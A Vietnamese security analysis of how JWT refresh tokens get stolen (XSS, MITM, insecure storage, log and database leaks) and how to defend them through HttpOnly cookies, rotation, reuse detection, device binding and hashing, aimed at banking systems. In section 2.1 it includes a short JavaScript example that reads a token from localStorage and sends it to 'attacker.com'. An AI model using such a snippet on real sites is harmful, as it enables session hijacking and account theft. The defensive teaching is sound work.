# PHÂN TÍCH RỦI RO VÀ CHIẾN LƯỢC BẢO VỆ REFRESH TOKEN

## 1. Giới thiệu

Trong các hệ thống xác thực hiện đại, JWT thường được triển khai theo mô hình Access Token và Refresh Token.

* Access Token có thời gian sống ngắn (ví dụ 15 phút).
* Refresh Token có thời gian sống dài hơn (ví dụ 7 ngày, 30 ngày hoặc lâu hơn).

Refresh Token giúp người dùng duy trì trạng thái đăng nhập mà không cần nhập lại mật khẩu liên tục. Tuy nhiên, chính vì thời gian tồn tại dài nên Refresh Token trở thành mục tiêu có giá trị cao đối với kẻ tấn công.

Nếu Refresh Token bị đánh cắp, kẻ tấn công có thể liên tục tạo Access Token mới và duy trì quyền truy cập trái phép vào tài khoản trong thời gian dài.

---

# PHẦN 1 - PHÂN TÍCH LOGIC

## 2. Các kịch bản Refresh Token bị đánh cắp

### 2.1. Tấn công Cross-Site Scripting (XSS)

XSS xảy ra khi ứng dụng cho phép chèn mã JavaScript độc hại vào trang web.

Ví dụ:

```javascript
const token = localStorage.getItem("refreshToken");
fetch("https://attacker.com/steal", {
    method: "POST",
    body: token
});
```

Nếu Refresh Token được lưu trong LocalStorage hoặc SessionStorage, đoạn script độc hại có thể đọc và gửi token cho hacker.

Kết quả:

* Hacker lấy được Refresh Token.
* Hacker tạo Access Token mới bất cứ lúc nào.
* Người dùng không phát hiện được.

---

### 2.2. Tấn công Man-In-The-Middle (MITM)

MITM xảy ra khi dữ liệu truyền giữa client và server bị nghe lén hoặc chỉnh sửa.

Nguyên nhân:

* Không sử dụng HTTPS.
* Cấu hình TLS không an toàn.
* Kết nối qua WiFi công cộng không bảo mật.

Trong trường hợp này:

* Refresh Token bị chặn bắt trên đường truyền.
* Hacker sử dụng token để truy cập tài khoản người dùng.

---

### 2.3. Lưu trữ không an toàn trên Client

Nhiều ứng dụng lưu Refresh Token trong:

* LocalStorage
* SessionStorage
* File cấu hình trên thiết bị

Nếu:

* Máy tính bị nhiễm malware.
* Trình duyệt có extension độc hại.
* Thiết bị bị mất hoặc bị truy cập trái phép.

Refresh Token có thể bị đánh cắp dễ dàng.

---

### 2.4. Rò rỉ từ hệ thống Log

Một số lập trình viên vô tình ghi toàn bộ request hoặc response vào log:

```text
RefreshToken=eyJhbGciOiJIUzI1Ni...
```

Nếu log bị lộ:

* Hacker có thể lấy Refresh Token trực tiếp.
* Không cần tấn công ứng dụng.

---

### 2.5. Rò rỉ cơ sở dữ liệu

Nếu Refresh Token được lưu dưới dạng plaintext trong database:

* SQL Injection
* Database bị xâm nhập

sẽ làm lộ toàn bộ Refresh Token của người dùng.

---

# 3. Hậu quả khi Refresh Token bị lộ

Refresh Token bị đánh cắp nguy hiểm hơn Access Token vì:

* Access Token thường chỉ tồn tại vài phút.
* Refresh Token có thể tồn tại nhiều ngày hoặc nhiều tuần.

Các hậu quả:

### 3.1. Chiếm quyền tài khoản lâu dài

Kẻ tấn công có thể:

* Liên tục tạo Access Token mới.
* Duy trì phiên đăng nhập trong thời gian dài.

Ngay cả khi Access Token hết hạn, hacker vẫn có thể tạo token mới.

---

### 3.2. Truy cập dữ liệu nhạy cảm

Đối với ứng dụng ngân hàng:

* Thông tin tài khoản.
* Lịch sử giao dịch.
* Số dư.
* Dữ liệu cá nhân.

đều có nguy cơ bị lộ.

---

### 3.3. Thực hiện giao dịch trái phép

Kẻ tấn công có thể:

* Chuyển tiền.
* Thanh toán hóa đơn.
* Thay đổi thông tin tài khoản.

gây thiệt hại tài chính nghiêm trọng.

---

### 3.4. Khó phát hiện

Do Refresh Token là token hợp lệ:

* Hệ thống thường coi request là hợp pháp.
* Người dùng có thể không phát hiện trong thời gian dài.

---

# 4. Đánh giá cơ chế Revoke Token hiện tại

Thông thường hệ thống chỉ thực hiện:

```text
Logout → Xóa Refresh Token khỏi database
```

Ưu điểm:

* Đơn giản.
* Dễ triển khai.

Tuy nhiên còn nhiều hạn chế.

### Hạn chế 1

Nếu hacker đã lấy được Refresh Token trước khi người dùng logout:

* Hacker vẫn có thể sử dụng token đó ngay lập tức.

---

### Hạn chế 2

Nếu hệ thống sử dụng Rotating Refresh Token nhưng không phát hiện token bị tái sử dụng:

* Hacker có thể tiếp tục duy trì phiên.

---

### Hạn chế 3

Nếu người dùng đăng nhập trên nhiều thiết bị:

* Thu hồi một token không ảnh hưởng tới các token khác.

---

### Hạn chế 4

Không phát hiện được hành vi bất thường:

Ví dụ:

* Hôm nay token được dùng tại Việt Nam.
* 5 phút sau token được dùng tại Mỹ.

Hệ thống vẫn chấp nhận.

---

# 5. Chiến lược bảo vệ nâng cao

## 5.1. Lưu Refresh Token bằng HTTP-Only Cookie

Thay vì:

```javascript
localStorage.setItem(...)
```

nên dùng:

```http
Set-Cookie:
HttpOnly
Secure
SameSite=Strict
```

Ưu điểm:

* JavaScript không thể đọc token.
* Giảm đáng kể nguy cơ XSS.

Đây là phương pháp được khuyến nghị trong môi trường sản phẩm.

---

## 5.2. Bắt buộc sử dụng HTTPS

Tất cả request phải đi qua:

```text
https://
```

Không cho phép:

```text
http://
```

Lợi ích:

* Mã hóa dữ liệu trên đường truyền.
* Giảm nguy cơ MITM.

---

## 5.3. Rotating Refresh Token

Đây là biện pháp rất quan trọng.

Nguyên tắc:

Khi Refresh Token được sử dụng:

```text
Refresh Token A
↓
Tạo Access Token mới
↓
Sinh Refresh Token B
↓
Vô hiệu hóa Refresh Token A
```

Kết quả:

* Mỗi Refresh Token chỉ dùng một lần.
* Hacker không thể sử dụng lại token cũ.

---

## 5.4. Phát hiện Token Reuse

Nếu hệ thống nhận thấy:

```text
Refresh Token A
```

đã bị vô hiệu hóa nhưng vẫn tiếp tục được sử dụng.

Điều đó cho thấy:

* Token đã bị đánh cắp.

Khi đó hệ thống nên:

* Thu hồi toàn bộ phiên.
* Yêu cầu đăng nhập lại.
* Gửi cảnh báo bảo mật cho người dùng.

---

## 5.5. Gắn Refresh Token với Device ID

Mỗi token liên kết với:

* Device ID
* User Agent
* Thiết bị cụ thể

Ví dụ:

```text
User A
 ├─ iPhone
 ├─ Laptop
 └─ Tablet
```

Lợi ích:

* Logout từng thiết bị.
* Thu hồi chính xác phiên bị nghi ngờ.

---

## 5.6. Giám sát hành vi bất thường

Hệ thống nên theo dõi:

* Địa chỉ IP.
* Quốc gia.
* Thiết bị.
* Tần suất refresh token.

Ví dụ:

```text
10:00 - Việt Nam
10:05 - Đức
```

Đây là hành vi bất thường.

Hệ thống nên:

* Khóa phiên.
* Yêu cầu xác thực lại.

---

## 5.7. Lưu Refresh Token dưới dạng Hash

Không lưu:

```text
eyJhbGciOiJI...
```

trực tiếp trong database.

Thay vào đó:

```text
SHA-256(token)
```

Lợi ích:

* Nếu database bị lộ, hacker không thể sử dụng token ngay lập tức.

---

# KẾT LUẬN

Refresh Token là thành phần quan trọng giúp cải thiện trải nghiệm người dùng nhưng đồng thời cũng là mục tiêu hấp dẫn của kẻ tấn công.

Các nguy cơ phổ biến bao gồm:

* XSS
* MITM
* Lưu trữ không an toàn
* Rò rỉ log
* Rò rỉ cơ sở dữ liệu

Nếu Refresh Token bị đánh cắp, hacker có thể duy trì quyền truy cập trong thời gian dài và thực hiện các hành vi trái phép.

Để bảo vệ hệ thống trong môi trường thực tế, cần kết hợp nhiều biện pháp:

1. Lưu Refresh Token bằng HTTP-Only SameSite Cookie.
2. Bắt buộc sử dụng HTTPS.
3. Áp dụng Rotating Refresh Token.
4. Phát hiện Token Reuse.
5. Gắn token với Device ID.
6. Theo dõi hành vi bất thường.
7. Lưu Refresh Token dưới dạng Hash.

Sự kết hợp các cơ chế trên giúp giảm thiểu đáng kể nguy cơ bị chiếm quyền tài khoản, nâng cao khả năng phát hiện sự cố bảo mật và bảo vệ hiệu quả tài sản cũng như dữ liệu của người dùng trong các hệ thống tài chính – ngân hàng hiện đại.
